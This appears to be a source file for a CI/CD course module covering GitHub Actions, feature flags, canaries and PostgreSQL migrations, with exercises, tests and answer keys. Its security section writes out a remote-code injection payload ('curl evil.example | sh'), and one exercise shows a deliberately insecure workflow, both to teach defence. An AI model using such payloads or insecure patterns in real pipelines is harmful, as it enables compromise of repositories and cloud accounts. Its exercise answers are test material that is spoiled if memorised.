// On the job, O2: from a change to everybody's screen (CP-0063). Written from sources read to the last line: GitHub Docs, Understanding GitHub Actions, Secure use reference, and OpenID Connect;
// Hodgson, Feature Toggles; Sato, Parallel Change; Google's SRE Workbook, chapter 16, Canarying Releases; The Twelve-Factor App, V; PostgreSQL 19, ALTER TABLE, CREATE INDEX and 13.3 Explicit Locking.
// The times for the table with five million rows were measured here, on PostgreSQL 19.0.
{
const { run, runjs, more, a, ask, box, c, tab } = window.BOOKKIT, ref = window.NEWREF;
ref('ghactions', 'GitHub, Understanding GitHub Actions, and the secure use reference', 'https://docs.github.com/en/actions/get-started/understand-github-actions', 'Documentation', 'Both in full. The second one reads like a list of accidents.');
ref('toggles', 'Hodgson, Feature Toggles', 'https://martinfowler.com/articles/feature-toggles.html', 'Article', 'In full. The four kinds, and the part on what they cost.');
ref('parchange', 'Sato, Parallel Change', 'https://martinfowler.com/bliki/ParallelChange.html', 'Article', 'In full, it’s two pages.');
ref('srecanary', 'Google, The Site Reliability Workbook, chapter 16: Canarying Releases', 'https://sre.google/workbook/canarying-releases/', 'Book', 'In full.');
ref('pgddl', 'PostgreSQL, ALTER TABLE, and Explicit Locking', 'https://www.postgresql.org/docs/current/sql-altertable.html', 'Documentation', 'The notes at the end of the first one, and the table of locks in the second.');

const esc = t => t.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
// A small world for the renaming: customers are written and read while the steps go on. Returns what went wrong, or null.
function world(steps, seed, names = true) {
  let s = seed; const rnd = n => (s = s * 16807 % 2147483647) % n;
  const cols = new Set(['name']), rows = Array.from({ length: 4 }, (_, i) => ({ truth: 'old' + i, name: 'old' + i })); let live = [{ reads: 'name', writes: ['name'] }], made = 0;
  const use = () => { for (let k = 0; k < 12; k++) for (const v of live) { const t = 'n' + made++, row = rnd(3) ? rows[rnd(rows.length)] : (rows.push({}), rows.at(-1)); for (const w of v.writes) { if (!cols.has(w)) return 'writes into ' + w + ', and there is no such column'; row[w] = t } row.truth = t; if (!cols.has(v.reads)) return 'reads ' + v.reads + ', and there is no such column'; if (names) for (const r of rows) for (const u of live) if (cols.has(u.reads) && r[u.reads] !== r.truth) return 'somebody sees a wrong name' } return null };
  for (const x of steps) {
    if (x.do === 'add') cols.add(x.column);
    else if (x.do === 'drop') { cols.delete(x.column); rows.forEach(r => delete r[x.column]) }
    else if (x.do === 'copy') { if (!cols.has(x.from) || !cols.has(x.to)) return 'copies a column that is not there'; rows.forEach(r => r[x.to] = r[x.from]) }
    else if (x.do === 'deploy') live = [live.at(-1), { reads: x.reads, writes: x.writes }];
    else return 'unknown step';
    const e = use(); if (e) return e;
  }
  const last = live.at(-1); return cols.size === 1 && cols.has('full_name') && live.every(v => v.reads === 'full_name' && v.writes.join() === 'full_name') ? null : 'not finished';
}

AW('O2', {
words: [
 ['CI, continuous integration', 2, 'Every change is built and tested by a machine before it goes in.'],
 ['CD, continuous delivery', 2, 'What’s gone in can be put in front of the users at any time, by pressing a button or without one.'],
 ['Pipeline, workflow, job, step', 2, 'The whole way, and its parts.'],
 ['Runner, agent', 2, 'The machine on which a job runs.'],
 ['Artifact, image tag, registry', 4, 'The thing that was built, its name, and the place where it’s kept.'],
 ['Flaky test', 5, 'A test that’s sometimes red although nothing has changed.'],
 ['Least privilege', 6, 'Each job gets only the rights that it needs.'],
 ['OIDC, short-lived credentials', 6, 'The job proves who it is and gets a key for a few minutes, instead of a stored password.'],
 ['Supply chain, pinning', 6, 'What you use from others, and fixing it to one exact version.'],
 ['Deploy and release', 7, 'The code is running there, and the users get to see it.'],
 ['Feature flag, toggle, kill switch', 8, 'A switch in the running program.'],
 ['Canary, progressive rollout', 9, 'First a few, and then more and more.'],
 ['Control group', 10, 'Those who still have the old version, at the same time.'],
 ['Rollback, roll forward', 11, 'Going back to the last version, or repairing and going on.'],
 ['Blue/green', 11, 'Two complete copies, and a switch in front.'],
 ['Expand and contract, parallel change', 13, 'First both, and then only the new one.'],
 ['Migration, DDL', 13, 'A change of the tables, and the SQL commands for it.'],
 ['Table lock, lock timeout', 14, 'Nobody else may touch the table, and how long you’ll wait for that.'],
 ['Table rewrite', 15, 'The database writes every row again.'],
 ['Backfill', 16, 'Filling a new column for the old rows.']],
real: `<p>This is a complete workflow for GitHub. It tests each change, and if something’s gone into <code>main</code>, it builds an image and puts it on a server at AWS. There isn’t a password in it anywhere.</p>
${c(`# .github/workflows/ship.yml
name: ship
on:
  pull_request:
  push: { branches: [main] }
permissions: { contents: read }
concurrency:
  group: ship-\${{ github.ref }}

jobs:
  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-node@v6
        with: { node-version: 24, cache: npm }
      - run: npm ci
      - run: npm run lint
      - run: npm test

  ship:
    if: github.ref == 'refs/heads/main'
    needs: test
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@v6
      - uses: aws-actions/configure-aws-credentials@&lt;commit&gt;
        with:
          role-to-assume: \${{ vars.DEPLOY_ROLE }}
          aws-region: us-west-2
      - run: ./build-and-push.sh \${{ github.sha }}
      - run: ./deploy.sh \${{ github.sha }}`)}
<p>Go through it from top to bottom. The rights are small for everybody, and only <code>ship</code> gets <code>id-token: write</code>, which it needs to prove who it is. <code>concurrency</code> makes sure that two of them don’t ship at the same time. <code>environment: production</code> can be set up so that a person has to say yes first. And the version comes from <code>github.sha</code>, the number of the commit, so you can always say what’s running. For <code>&lt;commit&gt;</code>, put in the full number of a version that you’ve looked at.</p>
<p>And this is what a careful change of a large table looks like:</p>
${c(`SET lock_timeout = '2s';
ALTER TABLE customers
  ADD COLUMN full_name text;

ALTER TABLE customers
  ADD CONSTRAINT full_name_there
  CHECK (full_name IS NOT NULL) NOT VALID;
ALTER TABLE customers
  VALIDATE CONSTRAINT full_name_there;

-- not inside a transaction:
CREATE INDEX CONCURRENTLY customers_full_name
  ON customers (full_name);

-- who's holding everybody up?
SELECT pid, state, now() - xact_start AS age,
       left(query, 40)
FROM pg_stat_activity
WHERE xact_start IS NOT NULL
ORDER BY age DESC;`)}`,
ticket: { title: 'The release went through, and the shop stood still for eleven minutes', from: 'From the head of engineering, Friday, 5:40 p.m.', text: '“At 4:02 the new version went out, with a migration that adds one column. From 4:02 to 4:13, nothing worked. At 4:13 it was suddenly fine again, and nobody had done anything. I’ve been told that adding a column takes a few milliseconds. I’d like to know on Monday what happened, and why it won’t happen again.”',
 done: ['You can say why it took eleven minutes, and why it stopped by itself.', 'There’s something in the pipeline that prevents it, and doesn’t depend on anybody remembering.', 'It’s written so that somebody who doesn’t know PostgreSQL can follow it.'],
 answer: `<p><b>What happened.</b> It’s true that the command takes a few milliseconds. But for those, it needs the table for itself. At 3:58 a report had begun that reads <code>customers</code>, and it ran until 4:13. So the command had to wait for the report, and everybody who came after it had to wait behind the command, even those who only wanted to read. When the report was done, it all went through in one second. That’s why nobody had to do anything.</p><p><b>How do you prove it?</b> In the log there’s the report with its beginning and its end, and if <code>log_lock_waits</code> is on, also who waited for whom. Don’t write it down as certain before you’ve seen one of the two. And then play it through on a copy: a transaction that stays open, the command, and a simple read.</p><p><b>So that it can’t happen again.</b> Each migration gets <code>lock_timeout</code> of two seconds, and is tried again a few times with a pause. Then at worst people wait for two seconds. It’s set in the script that runs the migrations, and not in each of them, or else somebody will forget it. A check in the pipeline looks for a few commands that are dangerous on large tables. And the long report moves to a copy of the database.</p><p><b>And for the head of engineering.</b> One paragraph: what the customers noticed, from when to when, why, and what’s different from today on. Not who wrote the migration. He didn’t ask, and it doesn’t matter, since anybody here would have written the same one.</p>` }
});

window.NEWMOD('O2', {
 level: 'L16', title: 'From a change to everybody’s screen', track: 'On the job', reads: ['ghactions', 'toggles', 'srecanary', 'parchange', 'pgddl'],
 gate: ['All checks in the page pass.', 'A project of yours goes out by itself after each merge, and you’ve gone back to the last version once, on purpose.'],
 viva: { q: '', points: ['Everything that a person would forget is done by a machine, in the same order each time', 'It’s built once, and exactly that thing goes through all stages', 'Quick checks first; a test that lies now and then gets repaired or thrown out', 'A job gets a key that’s valid for minutes, and only for what it does', 'Running and visible are two things, and there’s a switch in between, which goes away again', 'A few users first, compared with the others at the same time, and with enough of them to tell', 'For a while there are always two versions, and the tables have to suit both', 'Expand, fill, switch over, contract; and no command waits for a lock for long'] },
 ex: {
  'O2-1': { code: { contract: `<code>pipeline(jobs)</code>: a job is <code>{name, needs, minutes, ok}</code>. <code>needs</code> is a list of names, and may be missing. As soon as all that it needs have <i>passed</i>, it starts, and as many as you like may run at the same time. <code>ok: false</code> means that it’ll fail, and it takes its minutes all the same. If something that it needs has failed or was skipped, the job is skipped, and takes no time. Return <code>{minutes, jobs}</code>: <code>minutes</code> is when the last job that ran is done (0 if there was none), and <code>jobs</code> is an object with <code>'passed'</code>, <code>'failed'</code> or <code>'skipped'</code> for each name. If a job needs one that doesn’t exist, or if they wait for each other in a circle, throw an error before anything else.`,
   stub: `function pipeline(jobs) {\n  let minutes = 0;\n  const result = {};\n  for (const j of jobs) {\n    minutes += j.minutes;\n    result[j.name] = j.ok === false ? 'failed' : 'passed';\n  }\n  return { minutes, jobs: result };\n}\n`,
   tests: [
    ['Side by side, and one after the other', () => { const r = pipeline([{ name: 'ship', needs: ['unit', 'build'], minutes: 2 }, { name: 'lint', minutes: 1 }, { name: 'unit', needs: ['lint'], minutes: 4 }, { name: 'build', needs: ['lint'], minutes: 6 }]); return r.minutes === 9 && Object.values(r.jobs).every(x => x === 'passed') && Object.keys(r.jobs).length === 4 && pipeline([]).minutes === 0 }],
    ['After a failure', () => { const r = pipeline([{ name: 'lint', minutes: 1 }, { name: 'unit', needs: ['lint'], minutes: 4, ok: false }, { name: 'build', needs: ['lint'], minutes: 6 }, { name: 'ship', needs: ['unit', 'build'], minutes: 2 }, { name: 'tell', needs: ['ship'], minutes: 9 }]); return r.minutes === 7 && r.jobs.unit === 'failed' && r.jobs.build === 'passed' && r.jobs.ship === 'skipped' && r.jobs.tell === 'skipped' }],
    ['In a circle, or with somebody who isn’t there', () => { const bad = l => { try { pipeline(l); return false } catch { return true } }; return bad([{ name: 'a', needs: ['b'], minutes: 1 }, { name: 'b', needs: ['a'], minutes: 1 }]) && bad([{ name: 'a', needs: ['a'], minutes: 1 }]) && bad([{ name: 'a', needs: ['x'], minutes: 1 }]) && bad([{ name: 'z', minutes: 1, ok: false }, { name: 'a', needs: ['z', 'b'], minutes: 1 }, { name: 'b', needs: ['a'], minutes: 1 }]) && !bad([{ name: 'a', needs: [], minutes: 1 }]) }]] } },
  'O2-2': { code: { contract: `<code>makeFlags(config)</code> → <code>{isOn(flag, user), expired(today)}</code>. <code>config</code> is an object: name of the flag → <code>{percent, users, never, until}</code>, and each of the four may be missing. <code>isOn</code>: a flag that isn’t in there is off. Somebody in the list <code>never</code> has it off, and somebody in the list <code>users</code> has it on; <code>never</code> counts first. For everybody else, <code>percent</code> decides (0 if it’s missing): about that many in a hundred have it on. The same person always gets the same answer, also after a restart. If <code>percent</code> is raised, nobody who had it loses it. And two flags with 50 percent don’t pick the same people. <code>expired(today)</code> → the names of all flags whose <code>until</code> is before <code>today</code> (texts like <code>'2027-03-01'</code>), sorted.`,
   stub: `function makeFlags(config) {\n  return {\n    isOn(flag, user) {\n      return Math.random() * 100 < config[flag].percent;\n    },\n    expired(today) { return []; }\n  };\n}\n`,
   tests: [
    ['Lists, and what isn’t there', () => { const f = makeFlags({ a: { users: ['ann', 'bo'], never: ['bo'], percent: 0 }, b: {}, c: { percent: 100, never: ['cy'] } }); return f.isOn('a', 'ann') === true && f.isOn('a', 'bo') === false && f.isOn('a', 'cy') === false && f.isOn('b', 'ann') === false && f.isOn('zzz', 'ann') === false && f.isOn('c', 'cy') === false && f.isOn('c', 'x' + 5) === true }],
    ['About as many as it says, and always the same ones', () => { for (const p of [1, 10, 35, 50, 90]) { const on = () => { const f = makeFlags({ x: { percent: p } }); return Array.from({ length: 20000 }, (_, i) => f.isOn('x', 'user-' + i)) }; const r = on(), n = r.filter(Boolean).length / 200; if (Math.abs(n - p) > 1.6 || on().join() !== r.join()) return false } return true }],
    ['Nobody loses it when there are more', () => { let last = new Set(); for (const p of [0, 1, 5, 20, 50, 99, 100]) { const f = makeFlags({ x: { percent: p } }), now = new Set(Array.from({ length: 4000 }, (_, i) => i).filter(i => f.isOn('x', 'u' + i))); for (const i of last) if (!now.has(i)) return false; if (p === 100 && now.size !== 4000) return false; if (p === 0 && now.size) return false; last = now } return true }],
    ['Two flags, two different halves', () => { const f = makeFlags({ x: { percent: 50 }, y: { percent: 50 } }); let both = 0; for (let i = 0; i < 20000; i++) if (f.isOn('x', 'u' + i) && f.isOn('y', 'u' + i)) both++; return Math.abs(both / 200 - 25) < 2 }],
    ['What should have gone long ago', () => makeFlags({ z: { until: '2027-01-31' }, k: { until: '2026-12-01' }, a: { until: '2027-02-01' }, b: {} }).expired('2027-02-01').join() === 'k,z']] } },
  'O2-3': { code: { contract: `<code>judge(control, canary)</code>: both are <code>{requests, errors}</code>, counted at the same time. Return <code>'back'</code>, <code>'wait'</code> or <code>'on'</code>. Work out the two shares of errors, <i>p0</i> for the control and <i>p1</i> for the canary, and the share of both together, <i>p</i>. The difference <i>p1 − p0</i> is divided by √(p·(1−p)·(1/n0 + 1/n1)), and that’s <i>z</i> (0 if the root is 0). <code>'back'</code>, if z is greater than 3 and the canary has at least 5 errors. Otherwise <code>'wait'</code>, if the canary has fewer than 1,000 requests. Otherwise <code>'on'</code>. And <code>rollout(stages, measure)</code>: <code>stages</code> is a list of percentages, such as <code>[1, 10, 50, 100]</code>. For each of them, call <code>measure(percent)</code> → <code>{control, canary}</code>. On <code>'wait'</code> ask again at the same stage, but ten times at the most, and then give up. Return <code>{done, percent, asked}</code>: whether all stages went well, the percentage that it’s at afterwards (0 if it went back or was given up), and how often it asked.`,
   stub: `function judge(control, canary) {\n  return canary.errors > control.errors ? 'back' : 'on';\n}\nfunction rollout(stages, measure) {\n  for (const p of stages) measure(p);\n  return { done: true, percent: 100, asked: stages.length };\n}\n`,
   tests: [
    ['Bad, good, and too early to say', () => { const j = (a, b, c, d) => judge({ requests: a, errors: b }, { requests: c, errors: d }); return j(95000, 95, 5000, 1000) === 'back' && j(95000, 95, 5000, 6) === 'on' && j(95000, 95, 100, 20) === 'back' && j(95000, 95, 100, 1) === 'wait' && j(95000, 95, 100, 4) === 'wait' && j(9000, 0, 1000, 0) === 'on' && j(9000, 0, 999, 0) === 'wait' && j(90000, 9000, 10000, 1010) === 'on' && j(90000, 9000, 10000, 1200) === 'back' }],
    ['More errors, but not worse', () => judge({ requests: 1000, errors: 10 }, { requests: 9000, errors: 90 }) === 'on' && judge({ requests: 50000, errors: 500 }, { requests: 50000, errors: 100 }) === 'on'],
    ['From one percent to all', () => { const seen = [], r = rollout([1, 10, 50, 100], p => { seen.push(p); return { control: { requests: 1e5, errors: 100 }, canary: { requests: seen.length < 3 ? 300 : 5000, errors: 1 } } }); return r.done === true && r.percent === 100 && r.asked === 6 && seen.join() === '1,1,1,10,50,100' }],
    ['It goes wrong at 50, and nobody comes at 1', () => { const r = rollout([1, 10, 50, 100], p => ({ control: { requests: 5e4, errors: 50 }, canary: { requests: 5e4, errors: p < 50 ? 50 : 900 } })), q = rollout([1, 100], () => ({ control: { requests: 90, errors: 0 }, canary: { requests: 3, errors: 0 } })); return r.done === false && r.percent === 0 && r.asked === 3 && q.done === false && q.percent === 0 && q.asked === 10 }]] } },
  'O2-4': { code: { setup: world.toString(), contract: `The column <code>name</code> should be called <code>full_name</code>, and nobody may notice. <code>rename()</code> returns the list of steps. There are four kinds: <code>{do: 'add', column}</code>, <code>{do: 'drop', column}</code>, <code>{do: 'copy', from, to}</code> copies for all rows that are there, and <code>{do: 'deploy', reads, writes}</code> brings a new version of the program, where <code>reads</code> is the name of one column and <code>writes</code> a list of columns. After each deployment, <i>the version before it is still running as well</i>, on some of the servers, until the next one comes. In the beginning there’s one version, which reads and writes <code>name</code>. While you’re working, customers are added and changed all the time, by every version that’s running. Nobody may ever read a wrong name, or ask for a column that isn’t there. In the end there’s only <code>full_name</code>, and no running version knows the old one. At most ten steps.`,
   stub: `function rename() {\n  return [\n    { do: 'add', column: 'full_name' },\n    { do: 'copy', from: 'name', to: 'full_name' },\n    { do: 'deploy', reads: 'full_name', writes: ['full_name'] },\n    { do: 'drop', column: 'name' }\n  ];\n}\n`,
   tests: [
    ['Ten steps at the most, and it arrives', () => { const s = rename(); return Array.isArray(s) && s.length <= 10 && !['not finished', 'unknown step'].includes(world(s, 5)) }],
    ['Nobody asks for a column that isn’t there', () => { for (let k = 1; k < 30; k++) { const e = world(rename(), k * 77, false); if (e && e.includes('column')) return false } return true }],
    ['Nobody ever sees a wrong name', () => { for (let k = 1; k < 300; k++) if (world(rename(), k * 7919) !== null) return false; return true }]] } },
  'O2-5': { pset: { items: [
    { q: '400 tests, and each of them is red by mistake once in a thousand runs. In how many percent of all runs is at least one red?', ans: 33, tol: 1, sol: '1 − 0.999⁴⁰⁰ = 0.33. So every third change is stopped for nothing.' },
    { q: 'The new version fails for 20 percent of its requests, and it gets 5 percent of the traffic. What percentage of all requests fail because of it?', ans: 1, tol: 0.001, sol: '0.05 × 0.2. In the overall curve you can hardly see that.' },
    { q: 'It takes 12 minutes until somebody notices and goes back. 30,000 requests a minute. How many customers’ requests failed?', ans: 3600, tol: 1, sol: '360,000 × 1 percent.' },
    { q: 'And how many would it have been if everybody had got it at once?', ans: 72000, tol: 1, sol: '360,000 × 20 percent.' },
    { q: 'The canary gets 1 percent of 6,000 requests a minute. After how many minutes has it seen 1,000?', ans: 16.7, tol: 0.1, sol: '60 a minute.' },
    { q: 'Ten million rows in batches of 5,000, and each batch takes 120 ms. Then there’s a pause of 80 ms. How many minutes?', ans: 6.7, tol: 0.05, sol: '2,000 batches × 0.2 s = 400 s.' },
    { q: 'A report holds the table for 15 minutes. One minute after it began, a migration asks for the table, without a limit. How many minutes does somebody wait who wants to read right after that?', ans: 14, tol: 0, sol: 'The migration waits for the report, and he stands behind the migration.' },
    { q: 'And with <code>lock_timeout = 2s</code>, in seconds?', ans: 2, tol: 0, sol: 'Then the migration gives up, and the reader goes past the report, since those two don’t disturb each other.' }] } },
  'O2-6': { rubric: { given: `<p>A friend’s start-up ships like this, and he asks you to have a look at it. The repository is public.</p>${c(`on: [push, pull_request_target]
jobs:
  ship:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v6
        with:
          ref: \${{ github.event.pull_request
                 .head.sha }}
      - run: echo "\${{ github.event
                  .pull_request.title }}"
      - uses: somebody/quick-deploy@main
        with:
          key: \${{ secrets.AWS_ADMIN_KEY }}
      - run: npm install
      - run: npm test || true
      - run: psql $PROD -c "ALTER TABLE
          orders ALTER COLUMN id TYPE bigint"
      - run: ./deploy.sh latest`)}`, prompt: 'Write him what’s wrong with it, the most dangerous thing first. For each thing: what can happen, and what to do instead. And at the end, in three sentences, what he should change today, this week, and sometime.', points: [
    '<code>pull_request_target</code> with the code of a stranger: anybody can open a pull request, and his code runs with the secrets', 'And on a machine of his own, where it can settle down, since that isn’t thrown away afterwards', 'The title goes straight into the shell, so a title can contain commands; put it into an environment variable', 'A foreign action at <code>@main</code>, which gets an administrator’s key: whoever can change that repository has his AWS account; pin it, or do without', 'Administrator rights, and a key that’s valid for ever; OIDC with a role that may only do this', '<code>npm test || true</code> can’t be red, and the tests come after the key has already been handed out', '<code>npm install</code> may fetch other versions than yesterday; <code>npm ci</code>', 'Changing the type writes the whole table again and locks it while it does; a new column, copying in batches, switching over', 'The migration runs on every push, before the code, and without a limit for waiting', '<code>latest</code> says nothing; the commit’s number, and then you can go back', 'Everything goes to everybody at once, and there’s no way back described', 'Today: turn off that trigger, and exchange the key, since it has to count as stolen'] } }
 } }, {
why: `The change is written, somebody’s looked at it and said yes, and now it’s in the main line. And then? Somewhere there’s a server, and on it there’s the old version, and three thousand people are just looking at it. In many small companies that’s now a matter for one person who knows how it’s done, and he’d rather not do it on a Friday. You’re going to build the way from there to here so that it’s boring. A machine does it, in the same order each time. First only a few people get to see it. If it’s bad, you’re back in a minute. And then there’s one thing that can’t simply be put back, and that’s the database. For that one you need a trick with five steps, and it’s asked about in nearly every interview for a senior position.`,
order: '1 2 3 4 O2-1 5 6 O2-6 7 8 O2-2 9 10 O2-3 11 12 13 O2-4 14 15 16 O2-5 17 v',
lesson: `
<h3>1. Friday, four o’clock</h3>
<p>Somewhere there’s a note like this. It’s pinned to the wall, or it’s in a file with the name HOWTO-DEPLOY, and somebody’s added things by hand.</p>
${c(`
1. git pull (on the server!)
2. npm install
3. copy the .env from Mike's folder
4. run the new SQL (ask Mike which)
5. npm run build
6. restart. wait. look at the page.
7. if it's white: step 2 again
8. tell everybody in the chat`)}
<p>It works. It’s worked two hundred times. And then somebody skips the fourth one, because there’s usually nothing in it. Or Mike’s on vacation. Or step 2 fetches a library that came out this morning, and which nobody’s ever tried together with the rest.</p>
<p>And because it’s so unpleasant, it’s only done every two weeks. So then forty changes go out at the same time. And if the page is white, which of the forty was it? So everybody gets more careful, and it’s only done once a month, and then it’s eighty.</p>
<p>It goes the other way round, too. If it’s no trouble at all, you do it five times a day, with one change each. If something’s wrong then, you know what it was, because there’s only one thing that it can be. And taking one thing back is easy. So first of all it has to be no trouble.</p>

<h3>2. Somebody who never forgets anything</h3>
<p>So write the note for a machine. At GitHub it’s a file in the folder <code>.github/workflows</code>, and it lies in the project like any other file. So changes to it get looked at as well.</p>
${c(`
name: check
on: pull_request
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - uses: actions/setup-node@v6
        with: { node-version: 24 }
      - run: npm ci
      - run: npm test`)}
<p>From the top. <code>on</code> says when: each time somebody hands in a change. Under <code>jobs</code> there’s one job, and its name is <code>test</code>. For that, GitHub takes a fresh machine, with Linux on it and nothing else, and it’s thrown away afterwards. That’s called a <b>runner</b>. And then the <code>steps</code>, one after the other. Those with <code>uses</code> are finished pieces by other people: fetch the code, install Node. Those with <code>run</code> are commands, as you’d type them.</p>
<p>And that the machine’s empty is the best thing about it. “But it works on my computer” is settled for good. If there’s something that’s only on yours, it’ll be red here. And look at <code>npm ci</code>. It doesn’t fetch the newest libraries, but exactly those that are written in <code>package-lock.json</code>. So tomorrow you’ll get the same ones as today.</p>
<p>That each change is built and tried by a machine is called <b>continuous integration</b>, CI. And if what’s gone in can be sent out at any time, that’s <b>continuous delivery</b>, CD. People usually say both in one breath.</p>

<h3>3. What comes first?</h3>
<p>You’ve got a few checks. One looks if the code’s written tidily, and takes 20 seconds. The small tests take two minutes. Building takes three. And then there’s one that opens a real browser and orders something, and that takes eleven. In which order?</p>
${run('Every check finds something now and then. You can do the quick ones first, or the slow one first, or all of them at once. How long do people wait for bad news?', `
from itertools import permutations
# name: (minutes, finds something in … %)
checks = {'tidy': (.3, 8), 'small': (2, 12),
          'build': (3, 3), 'browser': (11, 4)}
def bad_news(order):
    time = total = 0
    p_ok = 1
    for name in order:
        minutes, p = checks[name]
        time += minutes
        total += p_ok * p/100 * time
        p_ok *= 1 - p/100
    return total / (1 - p_ok), time
quick = ['tidy', 'small', 'build', 'browser']
for order in [quick, quick[::-1]]:
    wait, all_ = bad_news(order)
    print(f'red after {wait:4.1f} min,'
          f' {all_:.1f} if all is well')
best = min(permutations(checks), key=
           lambda o: bad_news(o)[0])
print('best:', *best)
`)}
<p>About 4 minutes instead of 15. And if all’s well, it makes no difference. So put what’s quick in front. And what doesn’t need the others runs beside them, each on a machine of its own. Then the whole thing takes as long as the longest way through it, and no longer.</p>
<p>There isn’t a law about how long it may take. But watch yourself. If it takes four minutes, you’ll get a coffee and look at it. If it takes forty, you’ll start with something else, and by the time it’s red, you’ve forgotten what it was about.</p>

<h3>4. Build it once</h3>
<p>And when it’s all green, it’s sent out. So what’s sent out? It sounds like a silly question. The code, of course.</p>
<p>On the machine with the tests it was built, and it was good. And then it’s built once more, for the test server, and on Monday once more for the real one. Those are three different things! Perhaps there was a new version of the base image in between. Then you’ve tested one thing and shipped another.</p>
<p>So build it a single time, put a label on it, and from then on only carry <i>this one thing</i> around. It’s usually a container image, and the best label is the number of the commit: <code>shop:3f9c2a1</code>. Not <code>shop:latest</code>, since that’s something else tomorrow. And nothing gets changed inside it any more. If you need something different, you build a new one.</p>
<p>But on the test server it has to use a different database than on the real one. So what’s different from place to place doesn’t go into the image. It’s handed to it when it starts. In the well-known list with the twelve rules for such programs, it goes like this: the build, together with the settings for one place, is a <i>release</i>, and that has a number, too, and can’t be changed afterwards. And if you keep the last few of them, then going back is nothing special. You start the one from before.</p>

<h3>5. The test that lies</h3>
<p>It’s red. You haven’t touched anything near it. You press “again”, and it’s green. Everybody knows that, and everybody’s ashamed of it a little. It’s called a <b>flaky</b> test. Perhaps it waits for exactly one second for something that usually takes half a second. Once in a thousand times, it takes longer.</p>
${run('One time in a thousand, that’s nothing. How many tests do you need until it’s a nuisance?', `
for tests in [1, 50, 200, 700, 2000]:
    red = 1 - .999 ** tests
    print(f'{tests:5} tests: {red:5.1%} of'
          ' all runs lie')
`)}
<p>With 700 tests, every second change is stopped for no reason. And the worst thing isn’t the time. People learn from it. They learn, “red means: press again.” And then it’s really red one day, because of a real mistake, and somebody presses again, and then again.</p>
<p>So if one’s lying, take it out today, out of the way of the others, and put it on a list with a name next to it. And then repair it or throw it away. Very often it’s the same three things: it waits for a fixed time instead of waiting until something’s there, it depends on what another test left lying around, or it looks at the real clock. You’ve got a cure for that last one already, from the seam in the old code.</p>
<p>And how many of which kind? Most of them should be small and quick, a function and a few values. Some with a real database. And only a handful with a browser, for the two or three ways on which you earn your money.</p>

<h3>6. Who’s got the key?</h3>
<p>Now think about what this machine can do. It can change your server. So it’s got a key for it. And which programs run on it? Yours, and three hundred libraries, and the finished pieces by people whom you’ve never met. If one of those goes bad, he’s got the key as well.</p>
<p>So there are four habits, and they all cost you about an hour.</p>
<p><b>Little rights.</b> Right at the top of the file it says <code>permissions: contents: read</code>, and then everybody may read and nobody may write. And the one job that needs more gets more.</p>
<p><b>No key that stays valid.</b> The old way is to keep a password for AWS in the settings. Today the job says to GitHub, “Confirm to me who I am,” and gets a signed note: this job, from this project, from the main line. With that it goes to AWS, and AWS checks the signature, and looks up whether exactly this one is allowed to come in, and gives it a key that’s only valid as long as the job’s running. So there’s nothing lying around that could be stolen. It’s called <b>OIDC</b>.</p>
<p><b>Foreign pieces by number.</b> <code>@v3</code> is only a sticker, and its owner can stick it onto something else tomorrow. Write the full number of the commit instead. Nobody can change what’s behind it.</p>
<p><b>Never paste in what a stranger wrote.</b> This one surprises people.</p>
${c(`
- run: echo "\${{ github.event
           .pull_request.title }}"`)}
<p>GitHub puts the title into the line <i>before</i> the shell sees it. So if somebody calls his change <code>"; curl evil.example | sh; "</code>, then that’s a command, and your machine runs it. Give it to the shell as a variable, under <code>env:</code>, and write <code>"$TITLE"</code>, and then it’s only text. You know it from databases, it’s the same mistake in a different place.</p>

<h3>7. It’s there, and nobody sees it</h3>
<p>The new checkout takes three weeks. Do you keep it to yourself for three weeks? Then the others will have changed everything around it, and you’ll spend the fourth one putting it together. So you’d rather hand in a small piece each day. But then there’s half a checkout in the shop!</p>
<p>It may be in the shop. It only mustn’t be seen.</p>
${c(esc(`
if (flags.isOn('new-checkout', user))
  return newCheckout(cart);
return oldCheckout(cart);`))}
<p>That’s a <b>feature flag</b>, and it’s only an if. But it takes two things apart that everybody had thought were one. Putting the code on the server is <b>deploying</b>. Showing it to people is <b>releasing</b>. The first one’s done by a machine, ten times a day, and nobody notices. The second one’s done on Tuesday at ten, by somebody from marketing, with a click. And if it goes wrong, she clicks again.</p>
<p>And you can do it in portions, too. First for yourselves. Then for one in a hundred. But careful. If you roll dice for that, somebody will see the new checkout, reload the page, and it’s gone. The same person must always get the same answer, and without your having to write it down anywhere.</p>
${runjs('Turn the name into a number from 0 to 99, always in the same way. Whoever’s below 10 has it. What happens to those ten percent if you raise it to 30?', `
function bucket(text) {
  let h = 2166136261;
  for (const ch of text) {
    h ^= ch.charCodeAt(0);
    h = Math.imul(h, 16777619);
  }
  h ^= h >>> 15;
  h = Math.imul(h, 2246822507);
  h ^= h >>> 13;
  return (h >>> 0) % 100;
}
const people = ('ann bo cy dee eli fay'
  + ' gus hal ida jo').split(' ');
for (const p of people) {
  const b = bucket('new-checkout/' + p);
  const s = bucket('new-search/' + p);
  console.log(p, b,
    b &lt; 30 ? 'checkout' : '        ',
    s &lt; 30 ? 'search' : '');
}
let n = 0;
for (let i = 0; i &lt; 10000; i++)
  if (bucket('new-checkout/u' + i) &lt; 30) n++;
console.log(n, 'of 10000 are below 30');
`)}
<p>Whoever was below 10 is also below 30. So nobody loses it. And the name of the flag is in there as well, in front of the person. If you leave that out, it’s always the same people who get everything new first, and they’ll soon have had enough of you.</p>

<h3>8. Four kinds of switches</h3>
<p>They’re so handy that there are soon two hundred of them. And they’re not all the same.</p>
${tab(['Kind', 'What for', 'How long'], [
 ['Release', 'Half-finished things can go in', 'Days, a week or two'],
 ['Experiment', 'Half get A, half get B, and you count', 'Until there’s enough to count'],
 ['Emergency switch', 'Turn off the suggestions when everything’s overloaded', 'Short, or for ever'],
 ['Permission', 'Only for paying customers', 'For years']])}
<p>The first one has to go away again. And that’s the part that nobody does. After six weeks everybody’s got the new checkout, nobody thinks of the old one any more, and it’s still in the code, along with the if. And if somebody changes something there, he changes both of them, because he doesn’t know. And one day somebody flips it by mistake, and the checkout from two years ago comes back from the dead, and doesn’t fit the database any more. In 2012, Knight Capital lost about 460 million dollars, and an old switch that had been used again was part of the story.</p>
